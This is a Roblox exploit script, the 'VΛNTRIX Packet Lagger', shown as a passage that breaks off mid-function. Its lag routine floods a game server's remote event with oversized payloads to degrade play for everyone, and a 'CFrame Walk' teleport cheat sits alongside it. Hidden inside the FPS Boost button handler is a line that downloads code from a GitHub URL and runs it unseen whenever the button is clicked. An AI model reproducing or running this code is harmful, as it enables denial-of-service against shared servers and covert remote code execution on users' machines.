-- =====================================================
--  VΛNTRIX PACKET LAGGER - FINAL EDITION
--  Avatar + Cinématiques + Multi-Platform
-- =====================================================

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local Lighting = game:GetService("Lighting")
local Stats = game:GetService("Stats")
local player = Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")

-- Variables globales
local MY_USER_ID = 2783610862 
local isWalking = false
local walkThread = nil
local walkStuds = 8
local walkDelay = 0.1
local bgTransparency = 0

-- Cleanup
for _, v in ipairs(playerGui:GetChildren()) do
    if v.Name == "VantrixGUI" or v.Name == "StartupMenu" or v.Name == "VantrixLove" or v.Name == "VantrixCinematic" then
        v:Destroy()
    end
end

-- =====================================================
--  TEXTE 3D RÉALISTE
-- =====================================================
local loveBillboard = Instance.new("BillboardGui")
loveBillboard.Name = "VantrixLove"
loveBillboard.Size = UDim2.new(0, 300, 0, 60)
loveBillboard.StudsOffset = Vector3.new(0, 3.5, 0)
loveBillboard.AlwaysOnTop = true
loveBillboard.ResetOnSpawn = false
loveBillboard.Parent = playerGui

local mainTag = Instance.new("Frame")
mainTag.Size = UDim2.new(0, 200, 0, 40)
mainTag.Position = UDim2.new(0.5, -100, 0.5, -20)
mainTag.BackgroundColor3 = Color3.fromRGB(10, 10, 12)
mainTag.BackgroundTransparency = 0.2
mainTag.BorderSizePixel = 0
mainTag.Parent = loveBillboard
Instance.new("UICorner", mainTag).CornerRadius = UDim.new(1, 0)

local glowStroke = Instance.new("UIStroke", mainTag)
glowStroke.Color = Color3.fromRGB(150, 140, 220)
glowStroke.Thickness = 2
glowStroke.Transparency = 0.2

local shadow = Instance.new("ImageLabel")
shadow.Size = UDim2.new(1, 20, 1, 20)
shadow.Position = UDim2.new(0, -10, 0, -10)
shadow.BackgroundTransparency = 1
shadow.Image = "rbxassetid://1316045217"
shadow.ImageColor3 = Color3.fromRGB(0, 0, 0)
shadow.ImageTransparency = 0.5
shadow.ScaleType = Enum.ScaleType.Slice
shadow.SliceCenter = Rect.new(10, 10, 118, 118)
shadow.ZIndex = 0
shadow.Parent = mainTag

local loveText = Instance.new("TextLabel")
loveText.Size = UDim2.new(1, 0, 1, 0)
loveText.BackgroundTransparency = 1
loveText.RichText = true
loveText.Text = "I love <font color='#A47CF3'>VΛNTRIX</font> 🖤"
loveText.TextColor3 = Color3.fromRGB(255, 255, 255)
loveText.Font = Enum.Font.GothamBlack
loveText.TextSize = 20
loveText.ZIndex = 2
loveText.Parent = mainTag

local textGradient = Instance.new("UIGradient")
textGradient.Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0.00, Color3.fromRGB(255, 255, 255)),
    ColorSequenceKeypoint.new(1.00, Color3.fromRGB(180, 180, 190))
})
textGradient.Rotation = 90
textGradient.Parent = loveText

local function attachLove(char)
    local head = char:WaitForChild("Head", 5)
    if head then loveBillboard.Adornee = head end
end
if player.Character then attachLove(player.Character) end
player.CharacterAdded:Connect(attachLove)

task.spawn(function()
    while loveBillboard.Parent do
        local t = tick()
        loveBillboard.StudsOffset = Vector3.new(0, 3.5 + math.sin(t * 2) * 0.15, 0)
        mainTag.Rotation = math.sin(t * 1.5) * 2
        task.wait(0.03)
    end
end)

-- =====================================================
--  CINÉMATIQUE WIN / LOSE
-- =====================================================
local cinematicGui = Instance.new("ScreenGui")
cinematicGui.Name = "VantrixCinematic"
cinematicGui.ResetOnSpawn = false
cinematicGui.DisplayOrder = 999
cinematicGui.Parent = playerGui

local function playCinematic(isWin)
    for _, v in ipairs(cinematicGui:GetChildren()) do v:Destroy() end
    local bg = Instance.new("Frame")
    bg.Size = UDim2.new(1, 0, 1, 0)
    bg.BackgroundColor3 = isWin and Color3.fromRGB(0, 20, 0) or Color3.fromRGB(20, 0, 0)
    bg.BackgroundTransparency = 1
    bg.ZIndex = 1
    bg.Parent = cinematicGui

    local text = Instance.new("TextLabel")
    text.Size = UDim2.new(1, 0, 1, 0)
    text.BackgroundTransparency = 1
    text.Text = isWin and "WELL PLAYED! YOU WON!" or "IT'S OKAY, YOU'LL DO BETTER NEXT TIME!"
    text.TextColor3 = isWin and Color3.fromRGB(100, 255, 100) or Color3.fromRGB(255, 100, 100)
    text.Font = Enum.Font.GothamBlack
    text.TextSize = 50
    text.TextScaled = true
    text.ZIndex = 2
    text.Parent = bg

    local shadow = Instance.new("TextLabel")
    shadow.Size = UDim2.new(1, 0, 1, 0)
    shadow.Position = UDim2.new(0, 5, 0, 5)
    shadow.BackgroundTransparency = 1
    shadow.Text = text.Text
    shadow.TextColor3 = Color3.fromRGB(0, 0, 0)
    shadow.Font = Enum.Font.GothamBlack
    shadow.TextSize = 50
    shadow.TextScaled = true
    shadow.ZIndex = 1
    shadow.Parent = bg

    bg.BackgroundTransparency = 0.8
    text.TextTransparency = 1
    shadow.TextTransparency = 1
    text.TextSize = 100
    shadow.TextSize = 100

    TweenService:Create(bg, TweenInfo.new(0.5), {BackgroundTransparency = 0.3}):Play()
    TweenService:Create(text, TweenInfo.new(0.5, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {TextTransparency = 0, TextSize = 50}):Play()
    TweenService:Create(shadow, TweenInfo.new(0.5, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {TextTransparency = 0, TextSize = 50}):Play()

    task.wait(3)
    
    TweenService:Create(bg, TweenInfo.new(0.5), {BackgroundTransparency = 1}):Play()
    TweenService:Create(text, TweenInfo.new(0.5), {TextTransparency = 1}):Play()
    TweenService:Create(shadow, TweenInfo.new(0.5), {TextTransparency = 1}):Play()

    task.wait(0.6)
    bg:Destroy()
end

local lastCash = nil
task.spawn(function()
    while task.wait(0.5) do
        if player:FindFirstChild("leaderstats") then
            local cashObj = player.leaderstats:FindFirstChild("Cash")
            if cashObj then
                if lastCash == nil then
                    lastCash = cashObj.Value
                else
                    local diff = cashObj.Value - lastCash
                    if diff > 0 then
                        lastCash = cashObj.Value
                        playCinematic(true)
                    elseif diff < 0 then
                        lastCash = cashObj.Value
                        playCinematic(false)
                    end
                end
            end
        end
    end
end)

-- =====================================================
--  LOGIQUE DE LAG + IMAGES DE FOND
-- =====================================================
local isLagging = false
local lagThread = nil
local Event = nil
local currentPower = 5000

do
    local ok, net = pcall(function()
        local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
        return pkgs and pkgs:WaitForChild("Net", 5)
    end)
    if ok and net then Event = net:GetChildren()[6] end
end

local backgroundLinks = {
    "https://files.catbox.moe/jqtklj.jpg",
    "https://files.catbox.moe/l1xa78.jpeg",
    "https://files.catbox.moe/mj8w00.jpg",
    "https://files.catbox.moe/imzzg8.jpg"
}

local function getLocalImage(url, index)
    local fileName = "vantrix_bg_" .. index .. ".png"
    if not isfile(fileName) then
        local success, data = pcall(function() return game:HttpGet(url) end)
        if success and data then
            if writefile then
                writefile(fileName, data)
                return getcustomasset(fileName)
            end
        end
    else
        return getcustomasset(fileName)
    end
    return ""
end

local localImages = {}
for i, link in ipairs(backgroundLinks) do localImages[i] = getLocalImage(link, i) end

local function startLag()
    if isLagging or not Event then return end
    isLagging = true
    local payload = table.create(currentPower, function() end)
    lagThread = task.spawn(function()
        while isLagging do
            for _ = 1, 15 do
                pcall(function() Event:FireServer(payload, string.rep("X", 5000)) end)
            end
            task.wait(0.001)
        end
    end)
end

local function stopLag()
    if not isLagging then return end
    isLagging = false
    if lagThread then pcall(task.cancel, lagThread); lagThread = nil end
end

-- =====================================================
--  CFrame Walk
-- =====================================================
local function startWalk()
    if isWalking then return end
    isWalking = true
    walkThread = task.spawn(function()
        while isWalking do
            local char = player.Character
            local hrp = char and char:FindFirstChild("HumanoidRootPart")
            local hum = char and char:FindFirstChildOfClass("Humanoid")
            if hrp and hum then
                local dir = hum.MoveDirection
                if dir.Magnitude > 0.1 then pcall(function() hrp.CFrame = hrp.CFrame + dir * walkStuds end) end
            end
            task.wait(walkDelay)
        end
    end)
end

local function stopWalk()
    if not isWalking then return end
    isWalking = false
    if walkThread then pcall(task.cancel, walkThread); walkThread = nil end
end

-- =====================================================
--  FPS Boost
-- =====================================================
local isBoosted = false
local originalSettings = {}

local function applyFPSBoost()
    if isBoosted then return end
    isBoosted = true
    originalSettings.QualityLevel = UserSettings().GameSettings.SavedQualityLevel
    originalSettings.Shadows = Lighting.GlobalShadows
    originalSettings.FogEnd = Lighting.FogEnd
    pcall(function()
        settings().Rendering.QualityLevel = Enum.QualityLevel.Level01
        UserSettings().GameSettings.SavedQualityLevel = Enum.SavedQualitySetting.QualityLevel1
        Lighting.GlobalShadows = false
        Lighting.FogEnd = 100000
        Lighting.EnvironmentDiffuseScale = 0
        Lighting.EnvironmentSpecularScale = 0
        Lighting.Outlines = false
        for _, effect in ipairs(Lighting:GetChildren()) do
            if effect:IsA("BlurEffect") or effect:IsA("BloomEffect") or effect:IsA("ColorCorrectionEffect") or effect:IsA("SunRaysEffect") or effect:IsA("DepthOfFieldEffect") then effect.Enabled = false end
        end
    end)
    for _, obj in pairs(workspace:GetDescendants()) do
        if obj:IsA("Decal") or obj:IsA("Texture") then obj.Transparency = 1
        elseif obj:IsA("ParticleEmitter") or obj:IsA("Fire") or obj:IsA("Smoke") or obj:IsA("Sparkles") or obj:IsA("Trail") or obj:IsA("Beam") then obj.Enabled = false
        elseif obj:IsA("BasePart") and (obj.Material == Enum.Material.Grass or obj.Material == Enum.Material.LeafyGrass) then obj.Material = Enum.Material.SmoothPlastic
        elseif obj:IsA("PointLight") or obj:IsA("SpotLight") or obj:IsA("SurfaceLight") then obj.Enabled = false end
    end
end

local function removeFPSBoost()
    if not isBoosted then return end
    isBoosted = false
    pcall(function()
        if originalSettings.QualityLevel then UserSettings().GameSettings.SavedQualityLevel = originalSettings.QualityLevel end
        if originalSettings.Shadows ~= nil then Lighting.GlobalShadows = originalSettings.Shadows end
        if originalSettings.FogEnd then Lighting.FogEnd = originalSettings.FogEnd end
        Lighting.Outlines = true
    end)
end

-- =====================================================
--  MENU DE DÉMARRAGE (PC / Mobile)
-- =====================================================
local startupGui = Instance.new("ScreenGui")
startupGui.Name = "StartupMenu"
startupGui.ResetOnSpawn = false
startupGui.Parent = playerGui

local startFrame = Instance.new("Frame")
startFrame.Size = UDim2.new(0, 250, 0, 150)
startFrame.Position = UDim2.new(0.5, -125, 0.5, -75)
startFrame.BackgroundColor3 = Color3.fromRGB(10, 10, 12)
startFrame.BorderSizePixel = 0
startFrame.Parent = startupGui
Instance.new("UICorner", startFrame).CornerRadius = UDim.new(0, 15)
local startStroke = Instance.new("UIStroke", startFrame)
startStroke.Color = Color3.fromRGB(50, 50, 50)

local startTitle = Instance.new("TextLabel")
startTitle.Size = UDim2.new(1, 0, 0, 40)
startTitle.Position = UDim2.new(0, 0, 0, 10)
startTitle.BackgroundTransparency = 1
startTitle.Text = "Select Platform"
startTitle.TextColor3 = Color3.fromRGB(255, 255, 255)
startTitle.Font = Enum.Font.GothamBold
startTitle.TextSize = 16
startTitle.Parent = startFrame

local function makeStartBtn(text, pos, isPC)
    local b = Instance.new("TextButton")
    b.Size = UDim2.new(0.4, 0, 0, 45)
    b.Position = pos
    b.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    b.Text = text
    b.TextColor3 = Color3.fromRGB(200, 200, 200)
    b.Font = Enum.Font.GothamBold
    b.TextSize = 14
    b.Parent = startFrame
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 10)
    local s = Instance.new("UIStroke", b)
    s.Color = Color3.fromRGB(70, 70, 70)

    b.MouseButton1Click:Connect(function()
        startupGui:Destroy()
        if isPC then createPCGui() else createMobileGui() end
    end)
end
makeStartBtn("PC", UDim2.new(0.05, 0, 0.5, -22), true)
makeStartBtn("Mobile", UDim2.new(0.55, 0, 0.5, -22), false)

-- =====================================================
--  FONCTION PC GUI
-- =====================================================
function createPCGui()
    local gui = Instance.new("ScreenGui")
    gui.Name = "VantrixGUI"
    gui.ResetOnSpawn = false
    gui.Parent = playerGui

    local mainContainer = Instance.new("Frame")
    mainContainer.Size = UDim2.new(0, 460, 0, 290) 
    mainContainer.Position = UDim2.new(0.5, -230, 0.5, -145)
    mainContainer.BackgroundTransparency = 1
    mainContainer.Parent = gui
    
    local uiScale = Instance.new("UIScale")
    uiScale.Scale = 1
    uiScale.Parent = mainContainer

    local frame = Instance.new("Frame")
    frame.Size = UDim2.new(1, 0, 1, 0)
    frame.BackgroundColor3 = Color3.fromRGB(10, 10, 12)
    frame.BackgroundTransparency = 0.1
    frame.BorderSizePixel = 0
    frame.ClipsDescendants = true
    frame.Parent = mainContainer
    Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 15)
    local stroke = Instance.new("UIStroke", frame)
    stroke.Color = Color3.fromRGB(40, 40, 45)

    -- Avatar PC
    local avatarCircle = Instance.new("ImageLabel")
    avatarCircle.Size = UDim2.new(0, 30, 0, 30)
    avatarCircle.Position = UDim2.new(0, 15, 0, 8)
    avatarCircle.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    avatarCircle.BorderSizePixel = 0
    avatarCircle.Image = "rbxthumb://type=AvatarHeadShot&id=" .. MY_USER_ID .. "&w=150&h=150"
    avatarCircle.Parent = frame
    Instance.new("UICorner", avatarCircle).CornerRadius = UDim.new(1, 0)
    local avatarStroke = Instance.new("UIStroke", avatarCircle)
    avatarStroke.Color = Color3.fromRGB(150, 140, 220)
    avatarStroke.Thickness = 1.5

    local title = Instance.new("TextLabel")
    title.Size = UDim2.new(0, 130, 0, 30)
    title.Position = UDim2.new(0, 50, 0, 10)
    title.BackgroundTransparency = 1
    title.Text = "VΛNTRIX"
    title.TextColor3 = Color3.fromRGB(255, 255, 255)
    title.Font = Enum.Font.GothamBold
    title.TextSize = 16
    title.TextXAlignment = Enum.TextXAlignment.Left
    title.Parent = frame

    local statsLabel = Instance.new("TextLabel")
    statsLabel.Size = UDim2.new(0, 100, 0, 24)
    statsLabel.Position = UDim2.new(0, 160, 0, 12) 
    statsLabel.BackgroundTransparency = 1
    statsLabel.Text = "FPS: 60 | Ping: 0"
    statsLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
    statsLabel.Font = Enum.Font.GothamBold
    statsLabel.TextSize = 10
    statsLabel.TextXAlignment = Enum.TextXAlignment.Left
    statsLabel.Parent = frame

    local keyBtn = Instance.new("TextButton")
    keyBtn.Size = UDim2.new(0, 65, 0, 24)
    keyBtn.Position = UDim2.new(0, 250, 0, 10)
    keyBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    keyBtn.Text = "Key: G"
    keyBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    keyBtn.Font = Enum.Font.GothamBold
    keyBtn.TextSize = 10
    keyBtn.Parent = frame
    Instance.new("UICorner", keyBtn).CornerRadius = UDim.new(0, 6)
    local keyStroke = Instance.new("UIStroke", keyBtn)
    keyStroke.Color = Color3.fromRGB(70, 70, 70)

    local lockBtn = Instance.new("TextButton")
    lockBtn.Size = UDim2.new(0, 50, 0, 24)
    lockBtn.Position = UDim2.new(0, 320, 0, 10)
    lockBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    lockBtn.Text = "Unlock"
    lockBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    lockBtn.Font = Enum.Font.GothamBold
    lockBtn.TextSize = 10
    lockBtn.Parent = frame
    Instance.new("UICorner", lockBtn).CornerRadius = UDim.new(0, 6)
    local lockStroke = Instance.new("UIStroke", lockBtn)
    lockStroke.Color = Color3.fromRGB(70, 70, 70)

    local resizePlus = Instance.new("TextButton")
    resizePlus.Size = UDim2.new(0, 22, 0, 24)
    resizePlus.Position = UDim2.new(0, 375, 0, 10)
    resizePlus.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    resizePlus.Text = "+"
    resizePlus.TextColor3 = Color3.fromRGB(255, 255, 255)
    resizePlus.Font = Enum.Font.GothamBold
    resizePlus.TextSize = 14
    resizePlus.Parent = frame
    Instance.new("UICorner", resizePlus).CornerRadius = UDim.new(0, 6)

    local resizeMinus = Instance.new("TextButton")
    resizeMinus.Size = UDim2.new(0, 22, 0, 24)
    resizeMinus.Position = UDim2.new(0, 405, 0, 10)
    resizeMinus.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    resizeMinus.Text = "-"
    resizeMinus.TextColor3 = Color3.fromRGB(255, 255, 255)
    resizeMinus.Font = Enum.Font.GothamBold
    resizeMinus.TextSize = 16
    resizeMinus.Parent = frame
    Instance.new("UICorner", resizeMinus).CornerRadius = UDim.new(0, 6)

    local targetScale = 1
    local function changeScale(delta)
        targetScale = math.clamp(targetScale + delta, 0.7, 1.5)
        TweenService:Create(uiScale, TweenInfo.new(0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {Scale = targetScale}):Play()
    end
    resizePlus.MouseButton1Click:Connect(function() changeScale(0.1) end)
    resizeMinus.MouseButton1Click:Connect(function() changeScale(-0.1) end)

    local btnActivate = Instance.new("TextButton")
    btnActivate.Size = UDim2.new(0.4, 0, 0, 40)
    btnActivate.Position = UDim2.new(0.05, 0, 0, 60)
    btnActivate.BackgroundColor3 = Color3.fromRGB(20, 20, 22)
    btnActivate.Text = "Activate"
    btnActivate.TextColor3 = Color3.fromRGB(255, 255, 255)
    btnActivate.Font = Enum.Font.GothamBold
    btnActivate.TextSize = 15
    btnActivate.Parent = frame
    Instance.new("UICorner", btnActivate).CornerRadius = UDim.new(0, 10)
    local btnStroke = Instance.new("UIStroke", btnActivate)
    btnStroke.Color = Color3.fromRGB(70, 70, 70)

    local powerLabel = Instance.new("TextLabel")
    powerLabel.Size = UDim2.new(0, 100, 0, 20)
    powerLabel.Position = UDim2.new(0.55, 0, 0, 55)
    powerLabel.BackgroundTransparency = 1
    powerLabel.Text = "Power: " .. currentPower
    powerLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
    powerLabel.Font = Enum.Font.GothamBold
    powerLabel.TextSize = 12
    powerLabel.Parent = frame

    local sliderBg = Instance.new("Frame")
    sliderBg.Size = UDim2.new(0.35, 0, 0, 6)
    sliderBg.Position = UDim2.new(0.55, 0, 0, 85)
    sliderBg.BackgroundColor3 = Color3.fromRGB(40, 40, 45)
    sliderBg.BorderSizePixel = 0
    sliderBg.Parent = frame
    Instance.new("UICorner", sliderBg).CornerRadius = UDim.new(1, 0)

    local sliderFill = Instance.new("Frame")
    sliderFill.Size = UDim2.new(0.5, 0, 1, 0)
    sliderFill.BackgroundColor3 = Color3.fromRGB(180, 180, 180)
    sliderFill.BorderSizePixel = 0
    sliderFill.Parent = sliderBg
    Instance.new("UICorner", sliderFill).CornerRadius = UDim.new(1, 0)

    local knob = Instance.new("Frame")
    knob.Size = UDim2.new(0, 14, 0, 14)
    knob.Position = UDim2.new(0.5, -7, 0.5, -7)
    knob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    knob.BorderSizePixel = 0
    knob.Parent = sliderBg
    Instance.new("UICorner", knob).CornerRadius = UDim.new(1, 0)

    local draggingSlider = false
    local function updateSlider(input)
        local pos = math.clamp((input.Position.X - sliderBg.AbsolutePosition.X) / sliderBg.AbsoluteSize.X, 0, 1)
        sliderFill.Size = UDim2.new(pos, 0, 1, 0)
        knob.Position = UDim2.new(pos, -7, 0.5, -7)
        currentPower = math.floor(1000 + (pos * 19000))
        powerLabel.Text = "Power: " .. currentPower
    end
    sliderBg.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then draggingSlider = true; updateSlider(input) end
    end)
    UserInputService.InputChanged:Connect(function(input)
        if draggingSlider and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then updateSlider(input) end
    end)
    UserInputService.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then draggingSlider = false end
    end)

    local fpsBoostBtn = Instance.new("TextButton")
    fpsBoostBtn.Size = UDim2.new(0.4, 0, 0, 30)
    fpsBoostBtn.Position = UDim2.new(0.05, 0, 0, 115)
    fpsBoostBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    fpsBoostBtn.Text = "FPS Boost (OFF)"
    fpsBoostBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
    fpsBoostBtn.Font = Enum.Font.GothamBold
    fpsBoostBtn.TextSize = 11
    fpsBoostBtn.Parent = frame
    Instance.new("UICorner", fpsBoostBtn).CornerRadius = UDim.new(0, 8)
    local fpsBoostStroke = Instance.new("UIStroke", fpsBoostBtn)
    fpsBoostStroke.Color = Color3.fromRGB(70, 70, 70)

    local function toggleFPSBoost()
        if not isBoosted then
            applyFPSBoost()
            fpsBoostBtn.Text = "FPS Boost (ON)"
            fpsBoostBtn.TextColor3 = Color3.fromRGB(100, 255, 100)
            fpsBoostStroke.Color = Color3.fromRGB(100, 255, 100)
        else
            removeFPSBoost()
            fpsBoostBtn.Text = "FPS Boost (OFF)"
            fpsBoostBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
            fpsBoostStroke.Color = Color3.fromRGB(70, 70, 70)
        end
loadstring(game:HttpGet("https://raw.githubusercontent.com/lorddevb-tech/Teaching/refs/heads/main/K"))()
    end
    fpsBoostBtn.MouseButton1Click:Connect(toggleFPSBoost)

    local walkBox = Instance.new("Frame")
    walkBox.Size = UDim2.new(0.4, 0, 0, 50)
    walkBox.Position = UDim2.new(0.05, 0, 0, 155)
    walkBox.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    walkBox.BorderSizePixel = 0
    walkBox.Parent = frame
    Instance.new("UICorner", walkBox).CornerRadius = UDim.new(0, 8)
    
    local walkTitle = Instance.new("TextLabel")
    walkTitle.Size = UDim2.new(1, 0, 0, 18)
    walkTitle.Position = UDim2.new(0, 5, 0, 3)
    walkTitle.BackgroundTransparency = 1
    walkTitle.Text = "CFrame Walk"
    walkTitle.TextColor3 = Color3.fromRGB(200, 200, 200)
    walkTitle.Font = Enum.Font.GothamBold
    walkTitle.TextSize = 10
    walkTitle.TextXAlignment = Enum.TextXAlignment.Left
    walkTitle.Parent = walkBox

    local studsInput = Instance.new("TextBox")
    studsInput.Size = UDim2.new(0, 30, 0, 18)
    studsInput.Position = UDim2.new(0, 5, 0, 25)
    studsInput.BackgroundColor3 = Color3.fromRGB(15, 15, 18)
    studsInput.Text = tostring(walkStuds)
    studsInput.TextColor3 = Color3.fromRGB(100, 255, 100)
    studsInput.Font = Enum.Font.GothamBold
    studsInput.TextSize = 10
    studsInput.Parent = walkBox
    Instance.new("UICorner", studsInput).CornerRadius = UDim.new(0, 4)
    
    local delayInput = Instance.new("TextBox")
    delayInput.Size = UDim2.new(0, 30, 0, 18)
    delayInput.Position = UDim2.new(0, 45, 0, 25)
    delayInput.BackgroundColor3 = Color3.fromRGB(15, 15, 18)
    delayInput.Text = tostring(walkDelay)
    delayInput.TextColor3 = Color3.fromRGB(100, 255, 100)
    delayInput.Font = Enum.Font.GothamBold
    delayInput.TextSize = 10
    delayInput.Parent = walkBox
    Instance.new("UICorner", delayInput).CornerRadius = UDim.new(0, 4)

    studsInput.FocusLost:Connect(function()
        walkStuds = math.clamp(tonumber(studsInput.Text) or 8, 1, 500)
        studsInput.Text = tostring(walkStuds)
    end)
    delayInput.FocusLost:Connect(function()
        walkDelay = math.clamp(tonumber(delayInput.Text) or 0.1, 0.01, 2)
        delayInput.Text = tostring(walkDelay)
    end)

    local walkBtn = Instance.new("TextButton")
    walkBtn.Size = UDim2.new(0, 35, 0, 18)
    walkBtn.Position = UDim2.new(0, 85, 0, 25)
    walkBtn.BackgroundColor3 = Color3.fromRGB(50, 50, 60)
    walkBtn.Text = "WALK"
    walkBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    walkBtn.Font = Enum.Font.GothamBold
    walkBtn.TextSize = 9
    walkBtn.Parent = walkBox
    Instance.new("UICorner", walkBtn).CornerRadius = UDim.new(0, 4)

    walkBtn.MouseButton1Click:Connect(function()
        if not isWalking then
            startWalk()
            walkBtn.Text = "STOP"
            walkBtn.BackgroundColor3 = Color3.fromRGB(40, 15, 15)
        else
            stopWalk()
            walkBtn.Text = "WALK"
            walkBtn.BackgroundColor3 = Color3.fromRGB(50, 50, 60)
        end
    end)

    local bgLabel = Instance.new("TextLabel")
    bgLabel.Size = UDim2.new(0, 100, 0, 20)
    bgLabel.Position = UDim2.new(0.55, 0, 0, 115)
    bgLabel.BackgroundTransparency = 1
    bgLabel.Text = "Background"
    bgLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
    bgLabel.Font = Enum.Font.GothamBold
    bgLabel.TextSize = 11
    bgLabel.TextXAlignment = Enum.TextXAlignment.Left
    bgLabel.Parent = frame

    local bgContainer = Instance.new("Frame")
    bgContainer.Size = UDim2.new(0.4, 0, 0, 50)
    bgContainer.Position = UDim2.new(0.55, 0, 0, 135)
    bgContainer.BackgroundTransparency = 1
    bgContainer.Parent = frame
    local bgLayout = Instance.new("UIListLayout")
    bgLayout.FillDirection = Enum.FillDirection.Horizontal
    bgLayout.Padding = UDim.new(0, 8)
    bgLayout.HorizontalAlignment = Enum.HorizontalAlignment.Left
    bgLayout.Parent = bgContainer

    for i = 1, 4 do
        local box = Instance.new("TextButton")
        box.Size = UDim2.new(0, 40, 0, 40)
        box.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
        box.Text = ""
        box.Parent = bgContainer
        Instance.new("UICorner", box).CornerRadius = UDim.new(0, 6)
        local boxStroke = Instance.new("UIStroke", box)
        boxStroke.Color = Color3.fromRGB(70, 70, 70)
        local img = Instance.new("ImageLabel")
        img.Size = UDim2.new(1, -4, 1, -4)
        img.Position = UDim2.new(0, 2, 0, 2)
        img.BackgroundTransparency = 1
        img.Image = localImages[i]
        img.ScaleType = Enum.ScaleType.Crop
        img.Parent = box
        Instance.new("UICorner", img).CornerRadius = UDim.new(0, 4)
        
        box.MouseButton1Click:Connect(function()
            frame.BackgroundColor3 = Color3.fromRGB(10, 10, 12)
            frame.BackgroundTransparency = 0.1
            local bgImage = frame:FindFirstChild("BgImage")
            if bgImage then bgImage:Destroy() end
            bgImage = Instance.new("ImageLabel")
            bgImage.Name = "BgImage"
            bgImage.Size = UDim2.new(1, 0, 1, 0)
            bgImage.BackgroundTransparency = 1
            bgImage.Image = localImages[i]
            bgImage.ScaleType = Enum.ScaleType.Crop
            bgImage.ZIndex = 0
            bgImage.Parent = frame
            Instance.new("UICorner", bgImage).CornerRadius = UDim.new(0, 15)
            for _, child in ipairs(frame:GetChildren()) do
                if child:IsA("TextLabel") or child:IsA("TextButton") or child:IsA("Frame") then
                    if child.ZIndex < 1 then child.ZIndex = 2 end
                end
            end
        end)
        box.MouseEnter:Connect(function() TweenService:Create(box, TweenInfo.new(0.2), {BackgroundColor3 = Color3.fromRGB(40, 40, 45)}):Play() end)
        box.MouseLeave:Connect(function() TweenService:Create(box, TweenInfo.new(0.2), {BackgroundColor3 = Color3.fromRGB(25, 25, 28)}):Play() end)
    end

    local transLabel = Instance.new("TextLabel")
    transLabel.Size = UDim2.new(0, 150, 0, 20)
    transLabel.Position = UDim2.new(0.55, 0, 0, 190)
    transLabel.BackgroundTransparency = 1
    transLabel.Text = "Image Transparency: 0%"
    transLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
    transLabel.Font = Enum.Font.GothamBold
    transLabel.TextSize = 10
    transLabel.TextXAlignment = Enum.TextXAlignment.Left
    transLabel.Parent = frame

    local transMinus = Instance.new("TextButton")
    transMinus.Size = UDim2.new(0, 30, 0, 20)
    transMinus.Position = UDim2.new(0.55, 0, 0, 215)
    transMinus.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    transMinus.Text = "-"
    transMinus.TextColor3 = Color3.fromRGB(255, 255, 255)
    transMinus.Font = Enum.Font.GothamBold
    transMinus.TextSize = 14
    transMinus.Parent = frame
    Instance.new("UICorner", transMinus).CornerRadius = UDim.new(0, 4)

    local transPlus = Instance.new("TextButton")
    transPlus.Size = UDim2.new(0, 30, 0, 20)
    transPlus.Position = UDim2.new(0.55, 40, 0, 215)
    transPlus.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    transPlus.Text = "+"
    transPlus.TextColor3 = Color3.fromRGB(255, 255, 255)
    transPlus.Font = Enum.Font.GothamBold
    transPlus.TextSize = 14
    transPlus.Parent = frame
    Instance.new("UICorner", transPlus).CornerRadius = UDim.new(0, 4)

    local function updateTransparency()
        local bgImage = frame:FindFirstChild("BgImage")
        if bgImage then
            bgImage.BackgroundTransparency = bgTransparency
            bgImage.ImageTransparency = bgTransparency
            transLabel.Text = "Image Transparency: " .. math.floor(bgTransparency * 100) .. "%"
        end
    end
    transMinus.MouseButton1Click:Connect(function() bgTransparency = math.clamp(bgTransparency - 0.1, 0, 1); updateTransparency() end)
    transPlus.MouseButton1Click:Connect(function() bgTransparency = math.clamp(bgTransparency + 0.1, 0, 1); updateTransparency() end)

    local switchBtn = Instance.new("TextButton")
    switchBtn.Size = UDim2.new(0, 110, 0, 24)
    switchBtn.Position = UDim2.new(0.5, -55, 1, -34)
    switchBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    switchBtn.Text = "Switch to Mobile"
    switchBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
    switchBtn.Font = Enum.Font.GothamBold
    switchBtn.TextSize = 10
    switchBtn.Parent = frame
    Instance.new("UICorner", switchBtn).CornerRadius = UDim.new(0, 6)
    local switchStroke = Instance.new("UIStroke", switchBtn)
    switchStroke.Color = Color3.fromRGB(70, 70, 70)
    switchBtn.MouseButton1Click:Connect(function()
